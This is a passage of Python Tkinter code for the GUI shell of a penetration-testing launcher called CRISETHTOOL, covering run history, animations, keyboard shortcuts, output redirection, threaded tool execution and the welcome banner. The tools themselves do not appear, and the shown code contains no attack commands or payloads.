        t.insert(tk.END, "\n  ◷  RUN HISTORY\n\n", "hdr")

        if not self._run_history:
            t.insert(tk.END,
                "  No tools have been run yet.\n"
                "  Select a tool and press ▶ RUN TOOL to get started.\n",
                "empty")
        else:
            for i, (ts, key, sec, name) in enumerate(reversed(self._run_history), 1):
                t.insert(tk.END, f"  {i:>3}.  ", "index")
                t.insert(tk.END, f"{ts}  ", "dim")
                t.insert(tk.END, f"[{sec}]", "sec")
                t.insert(tk.END, f"  #{key}  ", "dim")
                t.insert(tk.END, f"{name}\n", "name")

        t.insert(tk.END, "\n")
        t.configure(state=tk.DISABLED)

    # ══════════════════════════════════════════════════════════════════════
    #  ANIMATIONS
    # ══════════════════════════════════════════════════════════════════════

    def _pulse_run_btn(self):
        """Softly cycle the Run button colour when idle."""
        if not (self._running_thread and self._running_thread.is_alive()):
            t = (_math.sin(self._pulse_phase / 60 * _math.pi * 2) + 1) / 2
            r = int(0   + (0   - 0)   * t)  # stays 0
            g = int(255 + (180 - 255) * t)
            b = int(65  + (20  - 65)  * t)
            try:
                self._run_btn.configure(bg=f"#{r:02x}{g:02x}{b:02x}")
            except Exception:
                pass
            self._pulse_phase = (self._pulse_phase + 1) % 120
        self.root.after(60, self._pulse_run_btn)

    def _animate_status_dot(self):
        """Blink the status dot: fast yellow when running, steady green when idle."""
        if self._running_thread and self._running_thread.is_alive():
            self._status_dot_on = not self._status_dot_on
            try:
                self._dot_lbl.configure(fg=_YELLOW if self._status_dot_on else _BG3)
            except Exception:
                pass
            self.root.after(280, self._animate_status_dot)
        else:
            try:
                self._dot_lbl.configure(fg=_GREEN)
            except Exception:
                pass
            self.root.after(800, self._animate_status_dot)

    # ══════════════════════════════════════════════════════════════════════
    #  KEYBOARD SHORTCUTS
    # ══════════════════════════════════════════════════════════════════════

    def _bind_shortcuts(self):
        self.root.bind("<Control-r>", lambda e: self._run_selected())
        self.root.bind("<Control-R>", lambda e: self._run_selected())
        self.root.bind("<Control-l>", lambda e: self._clear_term())
        self.root.bind("<Control-L>", lambda e: self._clear_term())
        self.root.bind("<Escape>", lambda e: self._abort_tool())

    # ══════════════════════════════════════════════════════════════════════
    #  TERMINAL CONTEXT MENU
    # ══════════════════════════════════════════════════════════════════════

    def _show_ctx_menu(self, event):
        try:
            self._ctx_menu.tk_popup(event.x_root, event.y_root)
        finally:
            self._ctx_menu.grab_release()

    def _term_copy(self):
        try:
            text = self.term.get(tk.SEL_FIRST, tk.SEL_LAST)
            self.root.clipboard_clear()
            self.root.clipboard_append(text)
        except tk.TclError:
            pass

    def _term_select_all(self):
        self.term.configure(state=tk.NORMAL)
        self.term.tag_add(tk.SEL, "1.0", tk.END)
        self.term.configure(state=tk.DISABLED)

    # ══════════════════════════════════════════════════════════════════════
    #  I / O
    # ══════════════════════════════════════════════════════════════════════

    def _redirect_io(self):
        self._stream       = _TermStream(self.term, self.output_q)
        sys.stdout         = self._stream
        sys.stderr         = self._stream
        builtins.input     = _InputInterceptor(self)

    def _poll_output(self):
        try:
            while True:
                kind, data = self.output_q.get_nowait()
                if kind == "write":
                    self.term.configure(state=tk.NORMAL)
                    self._stream._parse_and_insert(data)
                    self.term.configure(state=tk.DISABLED)
                elif kind == "done":
                    self._set_status("READY", _GREEN)
                    self._term_write(
                        "\n  ── done ──────────────────────────────────────────────\n\n",
                        "dim")
                elif kind == "error":
                    self._term_write(f"\n  ✘  {data}\n", "error")
                    self._set_status("ERROR", _RED)
        except queue.Empty:
            pass
        self.root.after(30, self._poll_output)

    # ══════════════════════════════════════════════════════════════════════
    #  RUN / ABORT
    # ══════════════════════════════════════════════════════════════════════

    def _run_selected(self):
        if not self._selected_key:
            self._flash_info("  ⚠  Select a tool from the left panel first")
            return
        if self._running_thread and self._running_thread.is_alive():
            self._flash_info("  ⚠  A tool is still running — abort it first")
            return

        key = self._selected_key
        fn  = ALL_FEATURES.get(key)
        if not fn:
            self._term_write(f"  ✘  Tool #{key} not implemented.\n", "error")
            return

        sec, nm = TOOL_META.get(key, ("TOOL", fn.__name__))
        ts = datetime.now().strftime("%H:%M:%S")
        self._run_history.append((ts, key, sec, nm))

        self._show_tab("terminal")
        self._term_write(
            f"\n{'═'*72}\n  [{sec}]  {nm}  ·  #{key}  ·  {ts}\n{'═'*72}\n\n",
            "dim")
        self._set_status(f"RUNNING  #{key}", _YELLOW)

        def worker():
            try:
                fn()
            except KeyboardInterrupt:
                self.output_q.put(("write", "\n  ⚡  Aborted\n"))
            except SystemExit:
                pass
            except Exception as exc:
                self.output_q.put(("error", str(exc)))
            finally:
                self.output_q.put(("done", (sec, nm)))

        self._running_thread = threading.Thread(target=worker, daemon=True)
        self._running_thread.start()

    def _abort_tool(self):
        if self._running_thread and self._running_thread.is_alive():
            self._term_write("\n  ⚡  Abort requested (stops at next input prompt)\n", "warning")
            self._set_status("ABORTING…", _ORANGE)
        else:
            self._term_write("\n  Nothing running.\n", "dim")

    # ══════════════════════════════════════════════════════════════════════
    #  HELPERS
    # ══════════════════════════════════════════════════════════════════════

    def _flash_info(self, msg, color=_YELLOW):
        orig_text = self._info_lbl.cget("text")
        orig_fg   = self._info_lbl.cget("fg")
        self._info_lbl.configure(text=msg, fg=color)
        self.root.after(2200, lambda: self._info_lbl.configure(
            text=orig_text, fg=orig_fg))

    def _term_write(self, text, tag="normal"):
        self.term.configure(state=tk.NORMAL)
        self.term.insert(tk.END, text, tag)
        self.term.see(tk.END)
        self.term.configure(state=tk.DISABLED)

    def _clear_term(self):
        self.term.configure(state=tk.NORMAL)
        self.term.delete("1.0", tk.END)
        self.term.configure(state=tk.DISABLED)
        self._print_welcome()

    def _set_status(self, text, color):
        self._status_lbl.configure(text=text, fg=color)
        self._dot_lbl.configure(fg=color)

    def _tick_clock(self):
        self._clock_lbl.configure(text=datetime.now().strftime("%Y-%m-%d  %H:%M:%S"))
        self.root.after(1000, self._tick_clock)

    def _print_welcome(self):
        logo = (
            "\n"
            "  ██████╗██████╗ ██╗███████╗███████╗████████╗██╗  ██╗████████╗ ██████╗  ██████╗ ██╗     \n"
            "  ██╔════╝██╔══██╗██║██╔════╝██╔════╝╚══██╔══╝██║  ██║╚══██╔══╝██╔═══██╗██╔═══██╗██║     \n"
            "  ██║     ██████╔╝██║███████╗█████╗     ██║   ███████║   ██║   ██║   ██║██║   ██║██║     \n"
            "  ██║     ██╔══██╗██║╚════██║██╔══╝     ██║   ██╔══██║   ██║   ██║   ██║██║   ██║██║     \n"
            "  ╚██████╗██║  ██║██║███████║███████╗   ██║   ██║  ██║   ██║   ╚██████╔╝╚██████╔╝███████╗\n"
            "   ╚═════╝╚═╝  ╚═╝╚═╝╚══════╝╚══════╝   ╚═╝   ╚═╝  ╚═╝   ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝\n"
        )
        self._term_write(logo, "section")
        self._term_write(
            f"  v4.0  ·  {len(ALL_FEATURES)} tools  ·  API · AD/SMB · Post-Ex · Recon · Encode\n"
            "  For AUTHORIZED security testing ONLY\n\n"
            f"{'─'*72}\n\n"
            "  ← Select a tool from the left panel, then press  [>] RUN  or  Ctrl+R\n"
            "  Ctrl+L  to clear terminal   ·   Esc  to abort\n"
            "  Right-click the terminal for copy / clear options.\n\n",
            "dim")

    def run(self):
        self.root.mainloop()
        sys.stdout     = sys.__stdout__
        sys.stderr     = sys.__stderr__
        builtins.input = self._orig_input


# ══════════════════════════════════════════════════════════════════════════
if __name__ == "__main__":
    try:
        app = CrisethApp()
        app.run()
    except Exception as e:
        import traceback
        traceback.print_exc()
        print(f"\nFailed to launch CRISETHTOOL GUI: {e}\n")
    finally:
        try:
            input("Press Enter to exit...")
        except Exception:
            pass
